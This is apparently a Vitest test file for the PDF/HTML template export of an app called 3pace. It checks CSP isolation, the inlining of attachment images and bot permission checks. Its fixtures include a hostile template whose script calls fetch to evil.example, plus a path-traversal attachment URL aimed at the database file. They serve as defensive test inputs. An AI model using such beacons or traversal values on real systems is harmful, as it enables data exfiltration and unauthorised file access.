import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { exportDocToPdf, inlineTemplateAttachmentImages, TEMPLATE_EXPORT_CSP, TEMPLATE_ISOLATED_HEAD } from "../runtime/pdf-export.ts";
import { handleAssetAndStudioMutations } from "../crud-studio.ts";
import { type RunningThreePaceServer, startThreePaceServer } from "../index.ts";
import { issueMcpSessionToken, MCP_SESSION_HEADER } from "../runtime/mcp-session.ts";

/**
 * Astra closing #3 (round 2): template export isolation covers EVERY output, not only the Chrome input.
 *  - no Chrome / a failed render: the JSON `htmlFallback` and the `download=1` HTML are the isolated HTML (CSP meta
 *    first + CSP response header), never the raw template;
 *  - the CSP allows no 3pace origin at all; attachment images are resolved server-side (inside the attachments
 *    dir only, image types, size-capped) and inlined as data: URIs; anything else is dropped.
 */
const HOSTILE = `<!DOCTYPE html><html><head></head><body><script>fetch('https://evil.example/x')</script><img src="https://evil.example/p.png"><p>TEMPLATE-BODY</p></body></html>`;
const PNG = Buffer.from("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000a49444154789c6300010000050001", "hex");

let dir = "";
const saved = { disable: process.env.THREE_PACE_DISABLE_CHROME_PDF, path: process.env.THREE_PACE_CHROME_PATH };
beforeEach(() => {
  process.env.THREE_PACE_TEST_MODE = "1";
  process.env.THREE_PACE_DEMO_SEED = "0";
  dir = fs.mkdtempSync(path.join(os.tmpdir(), "tp-tpl-fallback-"));
});
afterEach(() => {
  fs.rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  for (const [k, v] of [["THREE_PACE_DISABLE_CHROME_PDF", saved.disable], ["THREE_PACE_CHROME_PATH", saved.path]] as const) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
});

const isolatedHead = (html: string) => {
  expect(html.startsWith(TEMPLATE_ISOLATED_HEAD)).toBe(true);
  expect(TEMPLATE_ISOLATED_HEAD).toContain("script-src 'none'");
};

describe("template export · fallback outputs stay isolated", () => {
  it("CSP admits no 3pace / loopback origin", () => {
    expect(TEMPLATE_EXPORT_CSP).not.toMatch(/127\.0\.0\.1|localhost|19300/);
    expect(TEMPLATE_EXPORT_CSP).toContain("img-src data: blob:");
  });

  it("no Chrome: html / htmlFallback are the isolated HTML", async () => {
    process.env.THREE_PACE_DISABLE_CHROME_PDF = "1";
    const r = await exportDocToPdf(dir, { id: "t1", title: "模板", kind: "pdf_template", content: HOSTILE } as never, {});
    expect(r.engine).toBe("html_only");
    isolatedHead(r.htmlFallback!);
    isolatedHead(r.html);
    expect(r.htmlFallback).toContain("TEMPLATE-BODY");
  });

  it("Chrome fails to produce a PDF: still the isolated HTML (client-marked template too)", async () => {
    const fake = path.join(dir, "chrome-fail.mjs");
    fs.writeFileSync(fake, `#!/usr/bin/env node\nprocess.exit(3);\n`, { mode: 0o755 });
    process.env.THREE_PACE_CHROME_PATH = fake;
    const r = await exportDocToPdf(dir, { id: "d1", title: "文档", kind: "doc", content: "" } as never, { html: HOSTILE, isolated: true });
    expect(r.engine).toBe("html_only");
    isolatedHead(r.htmlFallback!);
  });

  it("Astra round 3: ordinary docs are isolated by the server too (fallback carries the server CSP head)", async () => {
    process.env.THREE_PACE_DISABLE_CHROME_PDF = "1";
    const r = await exportDocToPdf(dir, { id: "d2", title: "文档", kind: "doc", content: "# 标题" } as never, {});
    expect(r.htmlFallback?.startsWith(TEMPLATE_ISOLATED_HEAD)).toBe(true);
  });

  it("attachment images are inlined only from the attachments dir (image types); everything else is dropped", () => {
    const att = path.join(dir, "attachments");
    fs.mkdirSync(att, { recursive: true });
    fs.writeFileSync(path.join(att, "att_ok-logo.png"), PNG);
    fs.writeFileSync(path.join(att, "att_txt-notes.txt"), "SECRET-NOTES");
    fs.writeFileSync(path.join(dir, "3pace.db"), "DB-BYTES");
    const html = [
      `<img src="/api/attachments/att_ok/logo.png">`,
      `<img src="http://127.0.0.1:19300/api/attachments/att_ok-logo.png">`,
      `<img src="/api/attachments/att_txt/notes.txt">`,
      `<img src="/api/attachments/..%2F3pace.db">`,
      `<div style="background:url('/api/attachments/att_missing/x.png')"></div>`,
    ].join("\n");
    const out = inlineTemplateAttachmentImages(html, dir);
    const b64 = PNG.toString("base64");
    expect(out.match(new RegExp(`data:image/png;base64,${b64.replace(/[+/=]/g, (c) => `\\${c}`)}`, "g"))).toHaveLength(2);
    expect(out).not.toContain("/api/attachments/");
    expect(out).not.toContain("127.0.0.1");
    expect(out).not.toContain(Buffer.from("SECRET-NOTES").toString("base64"));
    expect(out).not.toContain(Buffer.from("DB-BYTES").toString("base64"));
  });
});

describe("POST /api/docs/:id/export-pdf · template fallback over HTTP", () => {
  let srv: RunningThreePaceServer;
  afterEach(async () => {
    await srv?.close();
  });

  it("download=1 and JSON responses carry the isolated HTML + CSP header when Chrome is unavailable", async () => {
    process.env.THREE_PACE_DISABLE_CHROME_PDF = "1";
    srv = await startThreePaceServer({ port: 0, host: "127.0.0.1", dataDir: dir });
    const doc = handleAssetAndStudioMutations(srv.store).createDoc({ title: "模板", kind: "pdf_template", content: HOSTILE }).doc;
    const dl = await fetch(`${srv.baseUrl}/api/docs/${doc.id}/export-pdf?download=1`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" });
    expect(dl.status).toBe(200);
    expect(dl.headers.get("content-security-policy")).toBe(`${TEMPLATE_EXPORT_CSP}; sandbox`);
    expect(dl.headers.get("x-content-type-options")).toBe("nosniff");
    isolatedHead(await dl.text());

    const js = await fetch(`${srv.baseUrl}/api/docs/${doc.id}/export-pdf`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" });
    const body = (await js.json()) as { htmlFallback: string };
    isolatedHead(body.htmlFallback);
  });

  it("a bot without doc read permission gets an approval request, never the template HTML", async () => {
    process.env.THREE_PACE_DISABLE_CHROME_PDF = "1";
    srv = await startThreePaceServer({ port: 0, host: "127.0.0.1", dataDir: dir });
    const doc = handleAssetAndStudioMutations(srv.store).createDoc({ title: "模板", kind: "pdf_template", content: HOSTILE }).doc;
    srv.store.mutate("seed_bot", (snap) => {
      snap.bots.push({
        id: "bot_noread", name: "NoRead", ownerId: snap.me.id, dmThreadId: "th_dm_bot_noread", busy: false, skillIds: [], createdAt: Date.now(),
        callPolicy: { allowedCallers: ["*"], allowChatAndRead: false, allowDocAndSheetWrite: false, allowShellExecution: false, allowMiniAppWrite: false, allowBrowserControl: false, exposeOwnerPrivateMemoryInGroups: false },
      } as never);
    });
    const res = await fetch(`${srv.baseUrl}/api/docs/${doc.id}/export-pdf?download=1`, {
      method: "POST",
      headers: { "Content-Type": "application/json", [MCP_SESSION_HEADER]: issueMcpSessionToken("bot_noread", "") },
      body: "{}",
    });
    const text = await res.text();
    expect(text).not.toContain("TEMPLATE-BODY");
    expect(JSON.parse(text)).toMatchObject({ ok: false });
  });
});
